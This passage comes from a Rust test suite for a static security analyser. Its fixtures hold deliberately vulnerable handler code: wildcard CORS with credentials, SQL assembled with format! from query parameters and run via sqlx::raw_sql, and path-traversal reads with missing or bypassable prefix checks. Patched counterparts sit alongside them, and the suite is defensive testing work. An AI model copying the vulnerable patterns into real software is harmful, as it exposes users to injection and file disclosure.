[package]
name = "patched_patch_pinned"
version = "0.1.0"
edition = "2021"

[patch.crates-io]
serde = { git = "https://github.com/serde-rs/serde", rev = "0123456789abcdef0123456789abcdef01234567" }
local_shim = { path = "./crates/local_shim" }
"#,
    )]);
    assert!(
        rep_patched.findings.is_empty(),
        "FALSE POSITIVE in patched Cargo.toml [patch]: {:?}",
        rep_patched.findings
    );
}

/// 50. `actix-cors` & `warp` wildcard origin combined with credentials reflection bypass (CWE-942).
#[test]
fn cve_50_actix_cors_wildcard_with_credentials_bypass_cwe_942() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_cors_middleware() {
            let _actix = actix_cors::Cors::default()
                .allow_any_origin()
                .supports_credentials();
            let _warp = warp::cors()
                .allow_any_origin()
                .allow_credentials(true);
        }

        fn patched_cors_middleware() {
            let _actix = actix_cors::Cors::default()
                .allowed_origin("https://console.example.com")
                .supports_credentials();
            let _warp = warp::cors()
                .allow_origin("https://console.example.com")
                .allow_credentials(true);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_cors_middleware", RuleId::WebFrameworkWildcardCors);
    assert_vuln_caught(&rep, "vuln_cors_middleware", RuleId::PermissiveCors);
    assert_patched_clean(&rep, "patched_cors_middleware");
}

/// 51. Multi-hop 4-function interprocedural SQLi vs cross-function sanitizer return proof (CWE-89 / CWE-22).
#[test]
fn cve_51_multihop_4fn_interproc_sqli_vs_cross_fn_sanitizer_proof() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        use std::path::{Path, PathBuf};

        struct VerifiedVaultPath(PathBuf);

        fn hop4_run_raw_sql(_audit_tag: &str, raw_query: &str) {
            let _ = sqlx::raw_sql(raw_query);
        }

        fn hop3_compose_sql(clean_ws: &str) {
            let query = format!("SELECT id FROM ledger WHERE note = '{clean_ws}'");
            hop4_run_raw_sql("ledger", &query);
        }

        fn hop2_repo_scope(raw: &str) {
            let trimmed = raw.trim();
            hop3_compose_sql(trimmed);
        }

        fn hop1_service_entry(input: &str) {
            let owned = input.to_string();
            hop2_repo_scope(&owned);
        }

        async fn vuln_four_hop_sqli(Query(q): Query<SearchParams>) {
            hop1_service_entry(&q.note);
        }

        fn resolve_vault_entry(root: &Path, rel: &str) -> Result<VerifiedVaultPath, String> {
            let candidate = root.join(rel);
            let canon = std::fs::canonicalize(&candidate).map_err(|_| format!("missing: {rel}"))?;
            if !canon.starts_with(root) {
                return Err(format!("escape: {rel}"));
            }
            Ok(VerifiedVaultPath(canon))
        }

        fn open_vault_entry(root: &Path, rel: &str) -> Result<VerifiedVaultPath, String> {
            let safe = resolve_vault_entry(root, rel)?;
            Ok(safe)
        }

        async fn patched_cross_fn_sanitizer_caller(
            Path(rel): Path<String>,
        ) -> Result<Vec<u8>, String> {
            let root = tokio::fs::canonicalize("/srv/vault")
                .await
                .map_err(|_| "vault".to_string())?;
            let verified = open_vault_entry(&root, &rel).context("invalid path")?;
            tokio::fs::read(&verified.0)
                .await
                .map_err(|_| "io".to_string())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_four_hop_sqli", RuleId::SqlInjection);
    let four_hop_hit = rep
        .findings
        .iter()
        .find(|f| f.function.contains("vuln_four_hop_sqli") && f.rule == RuleId::SqlInjection)
        .expect("expected 4-hop SQLi finding");
    assert!(
        four_hop_hit.detail.contains("hop2_repo_scope")
            && four_hop_hit.detail.contains("hop4_run_raw_sql"),
        "expected multi-hop interprocedural trace, got: {}",
        four_hop_hit.detail
    );

    for clean_fn in [
        "resolve_vault_entry",
        "open_vault_entry",
        "patched_cross_fn_sanitizer_caller",
    ] {
        assert_patched_clean(&rep, clean_fn);
    }
    assert_proved_safe(
        &rep,
        "patched_cross_fn_sanitizer_caller",
        RuleId::PathTraversal,
    );
}

/// 52. Field-sensitive struct taint (`req.sql` unsafe vs `req.safe_table` proved safe) (CWE-89).
#[test]
fn cve_52_struct_field_taint_precision_unsafe_vs_safe_field() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        struct QueryEnvelope {
            sql: String,
            safe_table: String,
        }

        impl QueryEnvelope {
            fn exec_sql(&self) {
                let _ = sqlx::raw_sql(&self.sql);
            }

            fn exec_safe_table(&self) {
                let _ = sqlx::raw_sql(&self.safe_table);
            }
        }

        fn dispatch_envelope(env: &QueryEnvelope) {
            let _ = sqlx::raw_sql(&env.sql);
        }

        async fn vuln_struct_tainted_field(Query(q): Query<Params>) {
            let req = QueryEnvelope {
                sql: q.filter.clone(),
                safe_table: "invoices".to_string(),
            };
            let _ = sqlx::raw_sql(&req.sql);
        }

        async fn vuln_method_tainted_field(Query(q): Query<Params>) {
            let req = QueryEnvelope {
                sql: q.filter.clone(),
                safe_table: "invoices".to_string(),
            };
            req.exec_sql();
        }

        async fn vuln_interproc_tainted_field(Query(q): Query<Params>) {
            let req = QueryEnvelope {
                sql: q.filter.clone(),
                safe_table: "invoices".to_string(),
            };
            dispatch_envelope(&req);
        }

        async fn patched_struct_clean_field(Query(q): Query<Params>) {
            let req = QueryEnvelope {
                sql: q.filter.clone(),
                safe_table: "invoices".to_string(),
            };
            let _ = sqlx::raw_sql(&req.safe_table);
        }

        async fn patched_struct_strong_update(Query(q): Query<Params>) {
            let mut req = QueryEnvelope {
                sql: q.filter.clone(),
                safe_table: "invoices".to_string(),
            };
            req.sql = "SELECT 1".to_string();
            let _ = sqlx::raw_sql(&req.sql);
        }

        async fn patched_method_clean_field(Query(q): Query<Params>) {
            let req = QueryEnvelope {
                sql: q.filter.clone(),
                safe_table: "invoices".to_string(),
            };
            req.exec_safe_table();
        }

        async fn patched_interproc_clean_field(Query(q): Query<Params>) {
            let req = QueryEnvelope {
                sql: "SELECT 1".to_string(),
                safe_table: q.filter.clone(),
            };
            dispatch_envelope(&req);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_struct_tainted_field", RuleId::SqlInjection);
    assert_vuln_caught(&rep, "vuln_method_tainted_field", RuleId::SqlInjection);
    assert_vuln_caught(&rep, "vuln_interproc_tainted_field", RuleId::SqlInjection);

    for clean_fn in [
        "patched_struct_clean_field",
        "patched_struct_strong_update",
        "patched_method_clean_field",
        "patched_interproc_clean_field",
    ] {
        assert_patched_clean(&rep, clean_fn);
    }
}

/// 53. `Option`/`Result` combinator chains (`.map`, `.and_then`, `.ok_or` + `?`) taint vs parsed proofs (CWE-89).
#[test]
fn cve_53_option_result_combinator_chain_taint_vs_parsed_proof() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_combinator_map(Query(q): Query<Params>) {
            Some(q.term.clone()).map(|s| {
                let sql = format!("SELECT * FROM accounts WHERE handle = '{s}'");
                let _ = sqlx::raw_sql(&sql);
            });
        }

        async fn vuln_combinator_and_then(Query(q): Query<Params>) {
            let sql = Some(q.term.clone())
                .and_then(|s| Some(format!("SELECT * FROM accounts WHERE handle = '{s}'")))
                .unwrap_or_default();
            let _ = sqlx::raw_sql(&sql);
        }

        async fn vuln_combinator_try_operator(Query(q): Query<Params>) -> Result<(), String> {
            let val = Some(q.term.clone()).ok_or("missing").context("term required")?;
            let _ = sqlx::raw_sql(&format!("SELECT * FROM accounts WHERE handle = '{val}'"));
            Ok(())
        }

        async fn vuln_sanitized_with_tainted_fallback(Query(q): Query<Params>) {
            let val = q
                .id
                .parse::<u64>()
                .ok()
                .map(|n| n.to_string())
                .unwrap_or(q.fallback.clone());
            let _ = sqlx::raw_sql(&format!("SELECT * FROM accounts WHERE id = '{val}'"));
        }

        async fn patched_parsed_option_map(Query(q): Query<Params>) {
            q.id.parse::<u64>().ok().map(|id| {
                let sql = format!("SELECT * FROM accounts WHERE id = {id}");
                let _ = sqlx::raw_sql(&sql);
            });
        }

        async fn patched_parsed_unwrap_or_const(Query(q): Query<Params>) {
            let id = q.id.parse::<u64>().unwrap_or(0);
            let sql = format!("SELECT * FROM accounts WHERE id = {id}");
            let _ = sqlx::raw_sql(&sql);
        }
        "#,
    )]);

    for vuln_fn in [
        "vuln_combinator_map",
        "vuln_combinator_and_then",
        "vuln_combinator_try_operator",
        "vuln_sanitized_with_tainted_fallback",
    ] {
        assert_vuln_caught(&rep, vuln_fn, RuleId::SqlInjection);
    }

    for patched_fn in ["patched_parsed_option_map", "patched_parsed_unwrap_or_const"] {
        assert_patched_clean(&rep, patched_fn);
        assert_proved_safe(&rep, patched_fn, RuleId::SqlInjection);
    }
}

/// 54. `Arc<Mutex<T>>` lock-guard write propagation across aliases vs clean sibling field (CWE-89).
#[test]
fn cve_54_arc_mutex_lock_guard_write_propagation_vs_clean_field() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        use std::sync::{Arc, Mutex};

        struct SharedQueryState {
            sql: String,
            safe_table: String,
        }

        async fn vuln_arc_mutex_guard_write(Query(q): Query<Params>) {
            let shared = Arc::new(Mutex::new(String::new()));
            let alias = Arc::clone(&shared);
            {
                let mut guard = alias.lock().unwrap();
                *guard = q.filter.clone();
            }
            let copied = shared.lock().unwrap().clone();
            let _ = sqlx::raw_sql(&format!("SELECT * FROM audit WHERE expr = '{copied}'"));
        }

        async fn vuln_arc_mutex_struct_field_write(Query(q): Query<Params>) {
            let shared = Arc::new(Mutex::new(SharedQueryState {
                sql: String::new(),
                safe_table: "audit".to_string(),
            }));
            {
                let mut guard = shared.lock().unwrap();
                guard.sql = q.filter.clone();
            }
            let snap = shared.lock().unwrap();
            let _ = sqlx::raw_sql(&snap.sql);
        }

        async fn patched_arc_mutex_clean_sibling_field(Query(q): Query<Params>) {
            let shared = Arc::new(Mutex::new(SharedQueryState {
                sql: String::new(),
                safe_table: "audit".to_string(),
            }));
            {
                let mut guard = shared.lock().unwrap_or_else(|e| e.into_inner());
                guard.sql = q.filter.clone();
            }
            let snap = shared.lock().unwrap_or_else(|e| e.into_inner());
            let _ = sqlx::raw_sql(&snap.safe_table);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_arc_mutex_guard_write", RuleId::SqlInjection);
    assert_vuln_caught(&rep, "vuln_arc_mutex_struct_field_write", RuleId::SqlInjection);
    assert_patched_clean(&rep, "patched_arc_mutex_clean_sibling_field");
}

/// 55. CFG dominator & post-dominance `PathBuf::join` + `canonicalize` + `starts_with` proof (CWE-22).
#[test]
fn cve_55_cfg_post_dominance_canonicalize_starts_with_proof() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        use std::path::PathBuf;

        async fn vuln_canonicalize_missing_prefix_check(
            Path(rel): Path<String>,
        ) -> Result<Vec<u8>, ()> {
            let root = PathBuf::from("/srv/blobs");
            let joined = root.join(&rel);
            let resolved = std::fs::canonicalize(&joined).map_err(|_| ())?;
            std::fs::read(&resolved).map_err(|_| ())
        }

        async fn vuln_starts_with_log_only_no_early_return(
            Path(rel): Path<String>,
        ) -> Result<Vec<u8>, ()> {
            let root = std::fs::canonicalize("/srv/blobs").map_err(|_| ())?;
            let joined = root.join(&rel);
            let resolved = std::fs::canonicalize(&joined).map_err(|_| ())?;
            if !resolved.starts_with(&root) {
                tracing::warn!("path escape attempt");
            }
            std::fs::read(&resolved).map_err(|_| ())
        }

        async fn vuln_non_dominating_guard_branch(
            Path(rel): Path<String>,
            enforce: bool,
        ) -> Result<Vec<u8>, ()> {
            let root = std::fs::canonicalize("/srv/blobs").map_err(|_| ())?;
            let joined = root.join(&rel);
            let resolved = std::fs::canonicalize(&joined).map_err(|_| ())?;
            if enforce {
                if !resolved.starts_with(&root) {
                    return Err(());
                }
            }
            std::fs::read(&resolved).map_err(|_| ())
        }

        async fn patched_dominating_canonicalize_starts_with(
            Path(rel): Path<String>,
        ) -> Result<Vec<u8>, ()> {
            let root = tokio::fs::canonicalize("/srv/blobs").await.map_err(|_| ())?;
            let joined = root.join(&rel);
            let resolved = tokio::fs::canonicalize(&joined).await.map_err(|_| ())?;
            if !resolved.starts_with(&root) {
                return Err(());
            }
            tokio::fs::read(&resolved).await.map_err(|_| ())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_canonicalize_missing_prefix_check", RuleId::PathTraversal);
    assert_vuln_caught(&rep, "vuln_starts_with_log_only_no_early_return", RuleId::PathTraversal);
    assert_vuln_caught(&rep, "vuln_non_dominating_guard_branch", RuleId::PathTraversal);
    assert_patched_clean(&rep, "patched_dominating_canonicalize_starts_with");
    assert_proved_safe(
        &rep,
        "patched_dominating_canonicalize_starts_with",
        RuleId::PathTraversal,
    );

    // Explicitly verify CFG dominator and post-dominator invariants on the join -> canonicalize -> starts_with -> read shape.
    let span = SourceSpan {
        file: PathBuf::from("src/lib.rs"),
        line: 1,
        col: 1,
    };
    let func = FunctionIr {
        name: "canonicalize_guard_cfg".into(),
        qualified_name: "canonicalize_guard_cfg".into(),
        file: PathBuf::from("src/lib.rs"),
        span,
        params: vec![],
        param_types: vec![],
        has_self: false,
        is_handler_like: true,
        is_test: false,
        has_auth_extractor: false,
        uses_cookie_auth: false,
        has_csrf_guard: false,
        has_rate_limit: false,
        verifies_password_or_otp: false,
        entry: 0,
        blocks: vec![
            BasicBlock { id: 0, stmts: vec![], terminates: false }, // join + canonicalize + starts_with check
            BasicBlock { id: 1, stmts: vec![], terminates: true },  // !starts_with -> return Err(())
            BasicBlock { id: 2, stmts: vec![], terminates: false }, // verified starts_with branch
            BasicBlock { id: 3, stmts: vec![], terminates: true },  // fs::read(&resolved)
        ],
        edges: vec![
            (0, 1, EdgeKind::RefineTrue(vec![])),
            (0, 2, EdgeKind::RefineFalse(vec![])),
            (2, 3, EdgeKind::Unconditional),
        ],
    };

    let cfg = FunctionCfg::build(&func);
    assert!(cfg.dominates(0, 2));
    assert!(cfg.dominates(2, 3));
    assert!(cfg.strictly_dominates(0, 3));
    assert!(cfg.post_dominates(3, 2));
    assert!(!cfg.post_dominates(3, 0), "early Err branch prevents sink from post-dominating entry");

    let mut guard_edge = HashSet::new();
    guard_edge.insert((0, 2));
    assert!(
        !cfg.can_reach_without_guards(0, 3, &guard_edge, &HashSet::new()),
        "blocking the verified starts_with edge must cut every path from entry to read sink"
    );
}
